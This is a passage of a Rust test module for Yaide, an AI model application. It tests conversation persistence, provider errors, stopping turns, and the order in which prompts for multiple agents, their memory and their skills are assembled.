        b.scenario(vec![texte("ok", 1)]);
        let id = b.envoyer(None, "salut").unwrap();
        b.fini(&id).await;
        let sans_agent = b.requete(0);
        verifier_consignes_lsp(&sans_agent);

        let c = banc("a239-agent", true, None).await;
        let rel = c.agent("Relecteur", None);
        c.scenario(vec![texte("ok", 1)]);
        let id = c.envoyer_a(None, &[rel], "salut").unwrap();
        c.fini(&id).await;
        verifier_consignes_lsp(&c.requete(0));

        let d = banc("a239-sous", true, None).await;
        d.scenario(vec![sous("cherche-x"), texte("trouve", 5), texte("fin", 6)]);
        let id = d.envoyer(None, "lance").unwrap();
        d.fini(&id).await;
        verifier_consignes_lsp(&d.requete(1));
    }

    #[tokio::test]
    async fn REQ055_AC3_second_message_porte_tout_l_historique() {
        let b = banc("ac3", true, None).await;
        std::fs::write(b.dir.join("README.md"), "contenu-du-readme").unwrap();
        b.scenario(vec![
            appels(&[("c1", "read", json!({"path": "README.md"}))]),
            texte("fini", 1),
            texte("deuxieme", 1),
        ]);
        let id = b.envoyer(None, "premier").unwrap();
        b.fini(&id).await;
        b.envoyer(Some(&id), "second").unwrap();
        let v = b.fini(&id).await;
        assert_eq!(v["entrees"].as_array().unwrap().len(), 6);
        let r = b.requete(2);
        for t in ["premier", "contenu-du-readme", "fini", "second"] {
            assert!(r.contains(t), "{t} manque dans {r}");
        }
    }

    #[tokio::test]
    async fn REQ055_AC3_reprise_apres_relecture_du_fichier() {
        let b = banc("ac3r", true, None).await;
        b.scenario(vec![texte("reponse-un", 1), texte("reponse-deux", 1)]);
        let id = b.envoyer(None, "question-un").unwrap();
        b.fini(&id).await;
        let neuf = gestionnaire(&b.dir, &b.reglages);
        neuf.envoyer(Some(&id), &b.profil, "question-deux").unwrap();
        for _ in 0..250 {
            if neuf.lire(&id, 0).unwrap()["enCours"] == false {
                break;
            }
            tokio::time::sleep(Duration::from_millis(20)).await;
        }
        let r = b.requete(1);
        assert!(
            r.contains("question-un") && r.contains("reponse-un") && r.contains("question-deux")
        );
        assert_eq!(neuf.lire(&id, 0).unwrap()["total"], 4);
    }

    #[tokio::test]
    async fn REQ055_AC5_erreur_du_provider_finit_le_tour_et_on_renvoie() {
        let b = banc("ac5", true, None).await;
        b.scenario(vec![
            (429, json!({"error": "trop vite"}), 0),
            texte("ca marche", 1),
        ]);
        let id = b.envoyer(None, "un").unwrap();
        let v = b.fini(&id).await;
        let m = &v["entrees"][1];
        assert_eq!(m["type"], "message");
        assert_eq!(m["variante"], "erreur");
        assert_eq!(m["texte"], "OpenAI a refusé la requête (429).");
        assert!(m["detail"].as_str().unwrap().contains("trop vite"));
        b.envoyer(Some(&id), "deux").unwrap();
        let v = b.fini(&id).await;
        assert_eq!(v["entrees"][3]["texte"], "ca marche");
        assert!(!b.requete(1).contains("trop vite"));

        // adresse injoignable
        let port = {
            let l = std::net::TcpListener::bind("127.0.0.1:0").unwrap();
            l.local_addr().unwrap().port()
        };
        b.reglages
            .enregistrer_provider(
                "openai",
                &json!({"adresse": format!("http://127.0.0.1:{port}")}),
            )
            .unwrap();
        b.envoyer(Some(&id), "trois").unwrap();
        let v = b.fini(&id).await;
        let t = v["entrees"][5]["texte"].as_str().unwrap().to_string();
        assert!(
            t.starts_with("OpenAI est injoignable : ") && t.ends_with('.'),
            "{t}"
        );
    }

    #[tokio::test]
    async fn REQ055_AC6_sans_cle_refus_sans_requete_ni_fichier() {
        let b = banc("ac6", false, None).await;
        let r = b.envoyer(None, "salut").unwrap_err();
        assert_eq!(
            r,
            ErreurEnvoi::Refus(Refus {
                motif: "sans-cle",
                provider: Some("OpenAI")
            })
        );
        assert_eq!(b.nb_requetes(), 0);
        assert!(!b.dir.join(".yaide").join("conversations").exists());
        assert_eq!(b.g.liste(), json!([]));
        let r = b.g.envoyer(None, "inconnu", "salut").unwrap_err();
        assert_eq!(
            r,
            ErreurEnvoi::Refus(Refus {
                motif: "sans-profil",
                provider: None
            })
        );
    }

    #[tokio::test]
    async fn liste_ignore_les_fichiers_temporaires() {
        let b = banc("liste-tmp", false, None).await;
        let dossier = b.dir.join(".yaide").join("conversations");
        std::fs::create_dir_all(&dossier).unwrap();
        let c = json!({ "id": "a1", "titre": "t", "profil": "p", "cree": 1, "maj": 1,
            "enCours": false, "instructions": "", "tokens": 0, "entrees": [] });
        std::fs::write(dossier.join("a1.json"), c.to_string()).unwrap();
        std::fs::write(dossier.join("a1.tmp123"), c.to_string()).unwrap();
        assert_eq!(b.g.liste().as_array().unwrap().len(), 1);
    }

    fn resultats_dans(requete: &str) -> usize {
        let v: Value = serde_json::from_str(requete).unwrap();
        v["messages"]
            .as_array()
            .unwrap()
            .iter()
            .filter(|m| m["role"] == "tool")
            .count()
    }

    #[tokio::test]
    async fn REQ055_AC7_arreter_pendant_la_requete_et_pendant_bash() {
        let b = banc("ac7", true, None).await;
        // pendant la requête
        let mut lente = texte("trop tard", 1);
        lente.2 = 30_000;
        b.scenario(vec![lente]);
        let id = b.envoyer(None, "un").unwrap();
        b.attendre(&id, |_| b.nb_requetes() == 1).await;
        assert!(b.g.arreter(&id));
        let v = b.g.lire(&id, 0).unwrap();
        assert_eq!(v["enCours"], false);
        assert_eq!(v["entrees"][1], json!({"type": "fin", "texte": "Arrêté."}));

        // pendant bash, avec un second appel jamais commencé
        b.scenario(vec![
            appels(&[
                ("b1", "bash", json!({"command": "sleep 30"})),
                ("b2", "read", json!({"path": "absent.txt"})),
            ]),
            texte("repris", 1),
        ]);
        b.envoyer(Some(&id), "deux").unwrap();
        b.attendre(&id, |v| {
            v["entrees"]
                .as_array()
                .unwrap()
                .iter()
                .any(|e| e["type"] == "outil" && e["etat"] == "enCours")
        })
        .await;
        assert!(b.g.arreter(&id));
        let v = b.g.lire(&id, 0).unwrap();
        assert_eq!(v["enCours"], false);
        let e = v["entrees"].as_array().unwrap();
        let n = e.len();
        assert_eq!(e[n - 3]["id"], "b1");
        assert_eq!(e[n - 3]["etat"], "echec");
        assert_eq!(e[n - 3]["resultat"], "Stopped by the user.");
        assert_eq!(e[n - 2]["id"], "b2");
        assert_eq!(e[n - 2]["etat"], "echec");
        assert_eq!(e[n - 2]["resultat"], "Not run: stopped by the user.");
        assert_eq!(e[n - 1], json!({"type": "fin", "texte": "Arrêté."}));
        let disque: Value =
            serde_json::from_slice(&std::fs::read(b.fichier(&id)).unwrap()).unwrap();
        assert_eq!(disque["enCours"], false);
        assert_eq!(disque["entrees"].as_array().unwrap().len(), n);

        // le message suivant passe, avec un résultat par appel
        b.envoyer(Some(&id), "trois").unwrap();
        let v = b.fini(&id).await;
        assert_eq!(v["entrees"][n + 1]["texte"], "repris");
        assert_eq!(resultats_dans(&b.requete(b.nb_requetes() - 1)), 2);
    }

    #[tokio::test]
    async fn REQ055_AC9_en_cours_sans_tour_devient_interrompu() {
        let b = banc("ac9", true, None).await;
        let c = Conversation {
            id: "abc".into(),
            titre: "t".into(),
            profil: b.profil.clone(),
            cree: 1,
            maj: 1,
            en_cours: true,
            instructions: String::new(),
            tokens: 0,
            entrees: vec![
                Entree::Utilisateur { texte: "u".into() },
                Entree::Agent {
                    texte: String::new(),
                    auteur: None,
                    raisonnement: String::new(),
                    blocs: Vec::new(),
                },
                Entree::Outil {
                    id: "x".into(),
                    nom: "bash".into(),
                    arguments: json!({"command": "sleep 9"}),
                    argument: "sleep 9".into(),
                    etat: "enCours".into(),
                    resultat: String::new(),
                    auteur: None,
                    serveur: None,
                    outil: None,
                    etapes: None,
                },
            ],
            agents: vec![],
            actif: None,
            declenchee: false,
            restants: vec![],
            etape: None,
            demande: None,
        };
        b.g.sauver(&c).unwrap();
        let v = b.g.lire("abc", 0).unwrap();
        assert_eq!(v["enCours"], false);
        let e = v["entrees"].as_array().unwrap();
        assert_eq!(e.len(), 4);
        assert_eq!(e[2]["etat"], "echec");
        assert_eq!(
            e[3],
            json!({"type": "message", "variante": "alerte",
                   "texte": "Interrompu : Yaide a été arrêté.", "detail": ""})
        );
        let disque: Value =
            serde_json::from_slice(&std::fs::read(b.fichier("abc")).unwrap()).unwrap();
        assert_eq!(disque["enCours"], false);
        assert_eq!(disque["entrees"].as_array().unwrap().len(), 4);
        assert_eq!(b.g.lire("abc", 4).unwrap()["entrees"], json!([]));
        assert!(b.g.lire("../x", 0).is_none());
    }

    #[tokio::test]
    async fn REQ085_AC11_yaide_arrete_pendant_l_arrivee_sans_le_raisonnement() {
        let b = banc("ac85-11", true, None).await;
        let c = Conversation {
            id: "abc".into(),
            titre: "t".into(),
            profil: b.profil.clone(),
            cree: 1,
            maj: 1,
            en_cours: true,
            instructions: String::new(),
            tokens: 0,
            entrees: vec![Entree::Utilisateur { texte: "u".into() }],
            agents: vec![],
            actif: None,
            declenchee: false,
            restants: vec![],
            demande: None,
            etape: Some(Etape {
                phase: "raisonne",
                provider: "OpenAI",
                auteur: None,
                raisonnement: "pensée secrète".into(),
                rang: 1,
                sous_agent: None,
            }),
        };
        b.g.sauver(&c).unwrap();
        let brut = std::fs::read_to_string(b.fichier("abc")).unwrap();
        assert!(
            !brut.contains("pensée secrète") && !brut.contains("etape"),
            "{brut}"
        );
        let v = b.g.lire("abc", 0).unwrap();
        assert!(v.get("etape").is_none());
        assert_eq!(v["enCours"], false);
        assert_eq!(v["entrees"][1]["texte"], "Interrompu : Yaide a été arrêté.");
        assert!(!v.to_string().contains("pensée secrète"));
    }

    #[tokio::test]
    async fn REQ055_AC10_contexte_plein() {
        let b = banc("ac10", true, Some(100)).await;
        b.scenario(vec![texte("a", 100), texte("b", 1)]);
        let id = b.envoyer(None, "un").unwrap();
        b.fini(&id).await;
        let avant = std::fs::read(b.fichier(&id)).unwrap();
        let r = b.envoyer(Some(&id), "deux").unwrap_err();
        assert_eq!(
            r,
            ErreurEnvoi::Refus(Refus {
                motif: "contexte-plein",
                provider: Some("OpenAI")
            })
        );
        assert_eq!(b.nb_requetes(), 1);
        assert_eq!(std::fs::read(b.fichier(&id)).unwrap(), avant);
        assert_eq!(b.g.lire(&id, 0).unwrap()["total"], 2);
    }

    #[tokio::test]
    async fn refus_en_cours_pendant_un_tour() {
        let b = banc("encours", true, None).await;
        let mut lente = texte("a", 1);
        lente.2 = 30_000;
        b.scenario(vec![lente]);
        let id = b.envoyer(None, "un").unwrap();
        let r = b.envoyer(Some(&id), "deux").unwrap_err();
        assert_eq!(
            r,
            ErreurEnvoi::Refus(Refus {
                motif: "en-cours",
                provider: Some("OpenAI")
            })
        );
        assert_eq!(b.g.lire(&id, 0).unwrap()["total"], 1);
        assert_eq!(
            b.g.envoyer(Some("inconnue"), &b.profil, "x").unwrap_err(),
            ErreurEnvoi::Inconnue
        );
        b.g.arreter(&id);
    }

    // --- plusieurs agents (REQ-066, REQ-067) ---

    impl Banc {
        /// Un second profil, sur un autre modèle.
        fn profil2(&self) -> String {
            self.reglages
                .enregistrer_profil(&json!({"nom": "p2", "provider": "openai", "modele": "m2"}))
                .unwrap();
            self.reglages.vue()["profils"]
                .as_array()
                .unwrap()
                .iter()
                .find(|p| p["nom"] == "p2")
                .unwrap()["id"]
                .as_str()
                .unwrap()
                .to_string()
        }
        /// Un agent, avec son dossier sur le disque.
        fn agent(&self, nom: &str, profil: Option<&str>) -> Agent {
            let dossier = nom.to_lowercase();
            std::fs::create_dir_all(self.dir.join(".yaide/agents").join(&dossier)).unwrap();
            Agent {
                dossier,
                nom: nom.into(),
                avatar: String::new(),
                couleur: "violet".into(),
                profil: profil.map(String::from),
                declencheurs: Vec::new(),
            }
        }
        fn fichier_agent(&self, a: &Agent, nom: &str, texte: &str) {
            std::fs::write(
                self.dir.join(".yaide/agents").join(&a.dossier).join(nom),
                texte,
            )
            .unwrap();
        }
        fn envoyer_a(
            &self,
            conv: Option<&str>,
            agents: &[Agent],
            t: &str,
        ) -> Result<String, ErreurEnvoi> {
            self.g.envoyer_avec(conv, "", agents, t)
        }
        fn corps(&self, i: usize) -> Value {
            self.recues.lock().unwrap()[i].clone()
        }
    }

    fn roles(corps: &Value) -> Vec<(String, String)> {
        corps["messages"]
            .as_array()
            .unwrap()
            .iter()
            .map(|m| {
                (
                    m["role"].as_str().unwrap().to_string(),
                    m["content"].as_str().unwrap_or("").to_string(),
                )
            })
            .collect()
    }

    #[tokio::test]
    async fn REQ066_AC3_instructions_nom_racine_persona_agents_dans_l_ordre() {
        let b = banc("m-ac3", true, None).await;
        std::fs::write(b.dir.join("AGENTS.md"), "regle-maison-42").unwrap();
        let rel = b.agent("Relecteur", None);
        let tes = b.agent("Testeur", None);
        b.fichier_agent(&rel, "PERSONA.md", "persona-43");
        b.fichier_agent(&rel, "AGENTS.md", "memoire-44");
        b.scenario(vec![texte("a", 1), texte("b", 1)]);
        let id = b.envoyer_a(None, &[rel, tes], "salut").unwrap();
        b.fini(&id).await;
        let r = b.requete(0);
        let pos = |t: &str| r.find(t).unwrap_or_else(|| panic!("{t} absent de {r}"));
        assert!(pos("Your name is Relecteur") < pos("regle-maison-42"));
        assert!(pos("regle-maison-42") < pos("persona-43"));
        assert!(pos("persona-43") < pos("memoire-44"));
        assert!(r.contains("and with the agents Testeur, who answer in turn."));
        assert!(!b.requete(1).contains("persona-43"));
        assert!(b.requete(1).contains("Your name is Testeur"));
    }

    #[tokio::test]
    async fn REQ066_AC4_fichiers_absents_sans_erreur() {
        let b = banc("m-ac4", true, None).await;
        let rel = Agent {
            dossier: "sans-dossier".into(),
            ..b.agent("Relecteur", None)
        };
        b.scenario(vec![texte("ok", 1)]);
        let id = b.envoyer_a(None, &[rel], "salut").unwrap();
        let v = b.fini(&id).await;
        assert_eq!(v["entrees"][1]["texte"], "ok");
        assert!(v["entrees"]
            .as_array()
            .unwrap()
            .iter()
            .all(|e| e["type"] != "message"));
        assert!(!b.requete(0).contains("PERSONA"));
        assert!(b.requete(0).contains("You talk with the user."));
    }

    #[tokio::test]
    async fn REQ066_AC5_instructions_gardees_apres_modification() {
        let b = banc("m-ac5", true, None).await;
        let rel = b.agent("Relecteur", None);
        b.fichier_agent(&rel, "PERSONA.md", "ancien-persona");
        b.scenario(vec![texte("a", 1), texte("b", 1), texte("c", 1)]);
        let id = b.envoyer_a(None, std::slice::from_ref(&rel), "un").unwrap();
        b.fini(&id).await;
        b.fichier_agent(&rel, "PERSONA.md", "nouveau-persona");
        b.envoyer_a(Some(&id), &[], "deux").unwrap();
        b.attendre(&id, |v| v["total"] == 4 && v["enCours"] == false)
            .await;
        assert!(b.requete(1).contains("ancien-persona"));
        assert!(!b.requete(1).contains("nouveau-persona"));
        let neuve = b.envoyer_a(None, &[rel], "trois").unwrap();
        b.fini(&neuve).await;
        assert!(b.requete(2).contains("nouveau-persona"));
    }

    const LIGNE_MEMOIRE: &str = "Your memory (MEMOIRE.md): .yaide/agents/relecteur/MEMOIRE.md.";

    #[tokio::test]
    async fn REQ205_AC1_sans_memoire_meta_prompt_puis_memoire_vide_sans_creer_le_fichier() {
        let b = banc("m205-ac1", true, None).await;
        let rel = b.agent("Relecteur", None);
        b.fichier_agent(&rel, "AGENTS.md", "consigne-1");
        b.scenario(vec![texte("ok", 1)]);
        let id = b.envoyer_a(None, &[rel], "salut").unwrap();
        let v = b.fini(&id).await;
        assert_eq!(v["entrees"][1]["texte"], "ok");
        let r = b.requete(0);
        let pos = |t: &str| r.find(t).unwrap_or_else(|| panic!("{t} absent de {r}"));
        assert!(pos("consigne-1") < pos(LIGNE_MEMOIRE));
        assert!(pos(LIGNE_MEMOIRE) < pos("without being asked"));
        assert!(pos("without being asked") < pos("Your memory is empty."));
        for consigne in [
            "key points of a conversation",
            "whatever the user asks you to remember",
            "One short line per point",
            "Create the file if it does not exist",
            "erase what the user asks you to forget",
            "Never write a secret",
        ] {
            assert!(r.contains(consigne), "{consigne} absent");
        }
        assert!(!b.dir.join(".yaide/agents/relecteur/MEMOIRE.md").exists());
    }

    #[tokio::test]
    async fn REQ205_AC2_agents_puis_meta_prompt_puis_memoire() {
        let b = banc("m205-ac2", true, None).await;
        let rel = b.agent("Relecteur", None);
        b.fichier_agent(&rel, "AGENTS.md", "memoire-44");
        b.fichier_agent(&rel, "MEMOIRE.md", "souvenir-45");
        b.scenario(vec![texte("a", 1)]);
        let id = b.envoyer_a(None, &[rel], "salut").unwrap();
        b.fini(&id).await;
        let r = b.requete(0);
        let pos = |t: &str| r.find(t).unwrap_or_else(|| panic!("{t} absent de {r}"));
        assert!(pos("Your instructions (AGENTS.md):\\nmemoire-44") < pos(LIGNE_MEMOIRE));
        assert!(pos(LIGNE_MEMOIRE) < pos("souvenir-45"));
        assert!(!r.contains("Your memory is empty."));
        assert!(!r.contains("Your own notes"));
    }

    #[tokio::test]
    async fn REQ205_AC3_chacun_sa_memoire() {
        let b = banc("m205-ac3", true, None).await;
        let rel = b.agent("Relecteur", None);
        let tes = b.agent("Testeur", None);
        b.fichier_agent(&rel, "MEMOIRE.md", "souvenir-rel");
        b.fichier_agent(&tes, "MEMOIRE.md", "souvenir-tes");
        b.scenario(vec![texte("a", 1), texte("b", 1)]);
        let id = b.envoyer_a(None, &[rel, tes], "salut").unwrap();
        b.fini(&id).await;
        let (r0, r1) = (b.requete(0), b.requete(1));
        assert!(r0.contains(LIGNE_MEMOIRE) && r0.contains("souvenir-rel"));
        assert!(!r0.contains("souvenir-tes") && !r0.contains("agents/testeur"));
        assert!(r1.contains("Your memory (MEMOIRE.md): .yaide/agents/testeur/MEMOIRE.md."));
        assert!(r1.contains("souvenir-tes"));
        assert!(!r1.contains("souvenir-rel") && !r1.contains("agents/relecteur"));
    }

    #[tokio::test]
    async fn REQ205_AC4_l_agent_ecrit_sa_memoire_la_conversation_garde_la_sienne() {
        let b = banc("m205-ac4", true, None).await;
        let rel = b.agent("Relecteur", None);
        b.scenario(vec![
            appels(&[(
                "w1",
                "write",
                json!({"path": ".yaide/agents/relecteur/MEMOIRE.md",
                       "content": "- Préfère les tests en français."}),
            )]),
            texte("noté", 1),
            texte("autre", 1),
        ]);
        let id = b
            .envoyer_a(None, std::slice::from_ref(&rel), "retiens")
            .unwrap();
        b.fini(&id).await;
        assert_eq!(
            std::fs::read_to_string(b.dir.join(".yaide/agents/relecteur/MEMOIRE.md")).unwrap(),
            "- Préfère les tests en français."
        );
        assert!(b.requete(1).contains("Your memory is empty."));
        let neuve = b.envoyer_a(None, &[rel], "bonjour").unwrap();
        b.fini(&neuve).await;
        let r = b.requete(2);
        assert!(r.contains(LIGNE_MEMOIRE));
        assert!(r.contains("- Préfère les tests en français."));
        assert!(!r.contains("Your memory is empty."));
    }

    #[tokio::test]
    async fn REQ205_AC5_pas_de_memoire_sans_agent_ni_sous_agent_mais_au_tour_declenche() {
        let b = banc("m205-ac5", true, None).await;
        let rel = b.agent("Relecteur", None);
        b.fichier_agent(&rel, "MEMOIRE.md", "souvenir-45");
        b.scenario(vec![texte("a", 1)]);
        let id = b.envoyer(None, "salut").unwrap();
        b.fini(&id).await;
        assert!(!b.requete(0).contains("Your memory"));
        b.scenario(vec![sous("cherche"), texte("trouvé", 1), texte("fin", 1)]);
        let id = b
            .envoyer_a(None, std::slice::from_ref(&rel), "lance")
            .unwrap();
        b.fini(&id).await;
        assert!(b.requete(1).contains("Your memory (MEMOIRE.md)"));
        assert!(
            !b.requete(2).contains("Your memory"),
            "le sous-agent n'a pas de mémoire"
        );
        assert!(b.requete(3).contains("Your memory (MEMOIRE.md)"));
        // Tour déclenché (REQ-164) : même chemin que l'action « Agent » d'un workflow (REQ-195).
        b.scenario(vec![texte("ok", 1)]);
        let id = b.g.envoyer_declenche(&rel, "évènement").unwrap();
        b.fini(&id).await;
        let r = b.requete(4);
        assert!(r.contains(LIGNE_MEMOIRE) && r.contains("souvenir-45"));
    }

    fn skill(b: &Banc, a: &Agent, dossier: &str, contenu: &str) {
        let d = b
            .dir
            .join(".yaide/agents")
            .join(&a.dossier)
            .join("skills")
            .join(dossier);
        std::fs::create_dir_all(&d).unwrap();
        std::fs::write(d.join("SKILL.md"), contenu).unwrap();
    }

    #[tokio::test]
    async fn REQ255_AC1_sans_dossier_skills_consignes_puis_aucun_skill_sans_creer_le_dossier() {
        let b = banc("m255-ac1", true, None).await;
        let rel = b.agent("Relecteur", None);
        b.scenario(vec![texte("ok", 1)]);
        let id = b.envoyer_a(None, &[rel], "salut").unwrap();
        let v = b.fini(&id).await;
        assert_eq!(v["entrees"][1]["texte"], "ok");
        let r = b.requete(0);
        let pos = |t: &str| r.find(t).unwrap_or_else(|| panic!("{t} absent de {r}"));
        assert!(
            pos("Your memory is empty.")
                < pos("Your skills folder: .yaide/agents/relecteur/skills/.")
        );
        assert!(pos("Your skills folder:") < pos("read its SKILL.md"));
        assert!(pos("read its SKILL.md") < pos("You have no skills yet."));
        for consigne in [
            "`name: <name>`",
            "`description: <one line>`",
            "create or improve a skill in this folder",
            "when the user asks",
            "do not use or modify the skills of another agent",
        ] {
            assert!(r.contains(consigne), "{consigne} absent");
        }
        assert!(!b.dir.join(".yaide/agents/relecteur/skills").exists());
    }

    #[tokio::test]
    async fn REQ255_AC2_skills_listes_par_ordre_sans_le_corps() {
        let b = banc("m255-ac2", true, None).await;
        let rel = b.agent("Relecteur", None);
        skill(
            &b,
            &rel,
            "revue-pr",
            "---\nname: revue-pr\ndescription: Relire une pull request\n---\netape-46",
        );
        skill(
            &b,
            &rel,
            "audit",
            "---\nname: audit\ndescription: Auditer\n---\ncorps",
        );
        b.scenario(vec![texte("ok", 1)]);
        let id = b.envoyer_a(None, &[rel], "salut").unwrap();
        b.fini(&id).await;
        let r = b.requete(0);
        let ligne = "- revue-pr: Relire une pull request (.yaide/agents/relecteur/skills/revue-pr/SKILL.md)";
        assert!(r.contains(ligne), "{r}");
        assert!(r.contains("- audit: Auditer (.yaide/agents/relecteur/skills/audit/SKILL.md)"));
        assert!(r.find("- audit:").unwrap() < r.find(ligne).unwrap());
        assert!(!r.contains("etape-46"));
        assert!(!r.contains("You have no skills yet."));
    }

    #[tokio::test]
    async fn REQ255_AC3_skill_sans_entete_nom_du_dossier_et_elements_ignores() {
        let b = banc("m255-ac3", true, None).await;
        let rel = b.agent("Relecteur", None);
        skill(&b, &rel, "brut", "juste du texte");
        skill(
            &b,
            &rel,
            "partiel",
            "---\ndescription: Seulement une description\n---\n",
        );
        skill(&b, &rel, "vide", "---\nautre: x\n---\n");
        let skills = b.dir.join(".yaide/agents/relecteur/skills");
        std::fs::create_dir_all(skills.join("sans-skill-md")).unwrap();
        std::fs::write(skills.join("fichier-pose.md"), "---\nname: pose\n---").unwrap();
        b.scenario(vec![texte("ok", 1)]);
        let id = b.envoyer_a(None, &[rel], "salut").unwrap();
        let v = b.fini(&id).await;
        assert_eq!(v["entrees"][1]["texte"], "ok");
        let r = b.requete(0);
        assert!(
            r.contains("- brut: (no description) (.yaide/agents/relecteur/skills/brut/SKILL.md)")
        );
        assert!(
            r.contains("- vide: (no description) (.yaide/agents/relecteur/skills/vide/SKILL.md)")
        );
        assert!(r.contains(
            "- partiel: Seulement une description (.yaide/agents/relecteur/skills/partiel/SKILL.md)"
        ));
        assert!(!r.contains("sans-skill-md") && !r.contains("fichier-pose"));
    }

    #[tokio::test]
    async fn REQ255_AC4_l_agent_ecrit_un_skill_la_conversation_garde_ses_instructions() {
        let b = banc("m255-ac4", true, None).await;
        let rel = b.agent("Relecteur", None);
        b.scenario(vec![
            appels(&[(
                "w1",
                "write",
                json!({"path": ".yaide/agents/relecteur/skills/resume/SKILL.md",
                       "content": "---\nname: resume\ndescription: Résumer\n---\nméthode"}),
            )]),
            texte("fait", 1),
            texte("autre", 1),
        ]);
        let id = b
            .envoyer_a(None, std::slice::from_ref(&rel), "crée")
            .unwrap();
        b.fini(&id).await;
        assert!(b
            .dir
            .join(".yaide/agents/relecteur/skills/resume/SKILL.md")
            .is_file());
        assert!(b.requete(1).contains("You have no skills yet."));
        let neuve = b.envoyer_a(None, &[rel], "bonjour").unwrap();
        b.fini(&neuve).await;
        let r = b.requete(2);
        assert!(r.contains("- resume: Résumer (.yaide/agents/relecteur/skills/resume/SKILL.md)"));
        assert!(!r.contains("You have no skills yet."));
    }

    #[tokio::test]
    async fn REQ255_AC5_chacun_ses_skills() {
        let b = banc("m255-ac5", true, None).await;
        let rel = b.agent("Relecteur", None);
        let tes = b.agent("Testeur", None);
        skill(
            &b,
            &rel,
            "revue",
            "---\nname: revue\ndescription: D-rel\n---",
        );
        skill(
            &b,
            &tes,
            "recette",
            "---\nname: recette\ndescription: D-tes\n---",
        );
        b.scenario(vec![texte("a", 1), texte("b", 1)]);
        let id = b.envoyer_a(None, &[rel, tes], "salut").unwrap();
        b.fini(&id).await;
        let (r0, r1) = (b.requete(0), b.requete(1));
        assert!(r0.contains("Your skills folder: .yaide/agents/relecteur/skills/."));
        assert!(r0.contains("- revue: D-rel"));
        assert!(!r0.contains("recette") && !r0.contains("agents/testeur"));
        assert!(r1.contains("Your skills folder: .yaide/agents/testeur/skills/."));
        assert!(r1.contains("- recette: D-tes"));
        assert!(!r1.contains("revue") && !r1.contains("agents/relecteur"));
    }

    #[tokio::test]
    async fn REQ255_AC6_pas_de_skills_sans_agent_ni_sous_agent_mais_au_tour_declenche_et_workflow()
    {
        let b = banc("m255-ac6", true, None).await;
        let rel = b.agent("Relecteur", None);
        skill(
            &b,
            &rel,
            "revue",
            "---\nname: revue\ndescription: D-rel\n---",
        );
        b.scenario(vec![texte("a", 1)]);
        let id = b.envoyer(None, "salut").unwrap();
        b.fini(&id).await;
        assert!(!b.requete(0).contains("Your skills"));
        b.scenario(vec![sous("cherche"), texte("trouvé", 1), texte("fin", 1)]);
        let id = b
            .envoyer_a(None, std::slice::from_ref(&rel), "lance")
            .unwrap();
        b.fini(&id).await;
        assert!(b.requete(1).contains("Your skills folder:"));
        assert!(
            !b.requete(2).contains("Your skills"),
            "le sous-agent n'a pas de skills"
        );
        assert!(b.requete(3).contains("Your skills folder:"));
        b.scenario(vec![texte("ok", 1)]);
        let id = b.g.envoyer_declenche(&rel, "évènement").unwrap();
        b.fini(&id).await;
        let r = b.requete(4);
        assert!(r.contains("Your skills folder:") && r.contains("- revue: D-rel"));
        b.scenario(vec![texte("ok", 1)]);
        let (_tx, rx) = tokio::sync::watch::channel(false);
        b.g.tour_pour_workflow(&rel, "go", rx).await.unwrap();
        let r = b.requete(5);
        assert!(r.contains("Your skills folder:") && r.contains("- revue: D-rel"));
    }

    #[tokio::test]
    async fn REQ067_AC3_le_second_voit_la_reponse_du_premier_sans_ses_outils() {
        let b = banc("m-ac3b", true, None).await;
        let p2 = b.profil2();
        std::fs::write(b.dir.join("README.md"), "contenu-du-readme").unwrap();
        let rel = b.agent("Relecteur", Some(&b.profil.clone()));
        let tes = b.agent("Testeur", Some(&p2));
        b.scenario(vec![
            appels(&[("c1", "read", json!({"path": "README.md"}))]),
            texte("reponse-rel", 10),
            texte("reponse-tes", 20),
        ]);
        let id = b.envoyer_a(None, &[rel, tes], "go").unwrap();
        let v = b.fini(&id).await;
        assert_eq!(b.nb_requetes(), 3);
        assert_eq!(b.corps(0)["model"], "m");
        assert_eq!(b.corps(1)["model"], "m");
        assert_eq!(b.corps(2)["model"], "m2");
        let m = roles(&b.corps(2));
        assert_eq!(
            &m[1..],
            [(
                "user".to_string(),
                "go\n\n[Relecteur] reponse-rel".to_string()
            )]
        );
        assert!(!b.requete(2).contains("contenu-du-readme"));
        // le premier voit ses propres outils
        assert!(b.requete(1).contains("contenu-du-readme"));
        // auteurs, jetons, tour fini
        let e = v["entrees"].as_array().unwrap();
        assert_eq!(e.len(), 5);
        assert_eq!(e[2]["auteur"], "relecteur");
        assert_eq!(e[4]["auteur"], "testeur");
        assert_eq!(v["actif"], Value::Null);
        assert_eq!(v["tokens"], 20);
        assert_eq!(v["agents"][0]["tokens"], 10);
        assert_eq!(v["agents"][1]["tokens"], 20);
        assert!(v["agents"][0].get("instructions").is_none());
    }

    #[tokio::test]
    async fn REQ067_AC4_second_message_historique_et_reprise_apres_relecture() {
        let b = banc("m-ac4b", true, None).await;
        std::fs::write(b.dir.join("README.md"), "contenu-du-readme").unwrap();
        let rel = b.agent("Relecteur", None);
        let tes = b.agent("Testeur", None);
        b.scenario(vec![
            appels(&[("c1", "read", json!({"path": "README.md"}))]),
            texte("rep-rel", 1),
            texte("rep-tes", 1),
            texte("rel2", 1),
            texte("tes2", 1),
        ]);
        let id = b.envoyer_a(None, &[rel, tes], "go").unwrap();
        b.fini(&id).await;
        // Yaide redémarre : un nouveau gestionnaire relit le fichier
        let neuf = gestionnaire(&b.dir, &b.reglages);
        neuf.envoyer_avec(Some(&id), "", &[], "deux").unwrap();
        for _ in 0..250 {
            if neuf.lire(&id, 0).unwrap()["enCours"] == false {
                break;
            }
            tokio::time::sleep(Duration::from_millis(20)).await;
        }
        let v = neuf.lire(&id, 0).unwrap();
        assert_eq!(v["total"], 8, "{v}");
        assert_eq!(b.nb_requetes(), 5);
        let r = b.requete(3);
        assert!(r.contains("contenu-du-readme") && r.contains("tool_calls"));
        assert!(r.contains("rep-rel") && r.contains("deux"));
        assert!(r.contains("[Testeur] rep-tes"));
        let m = roles(&b.corps(4));
        let dernier = &m.last().unwrap().1;
        assert!(m[1].1.contains("[Relecteur] rep-rel"), "{m:?}");
        assert!(
            m.contains(&("assistant".to_string(), "rep-tes".to_string())),
            "{m:?}"
        );
        assert!(dernier.contains("[Relecteur] rel2"), "{m:?}");
        assert!(!b.requete(4).contains("contenu-du-readme"));
    }

    #[tokio::test]
    async fn REQ067_AC5_un_seul_agent() {
        let b = banc("m-ac5b", true, None).await;
        let rel = b.agent("Relecteur", None);
        b.scenario(vec![texte("seul", 3)]);
        let id = b.envoyer_a(None, &[rel], "go").unwrap();
        let v = b.fini(&id).await;
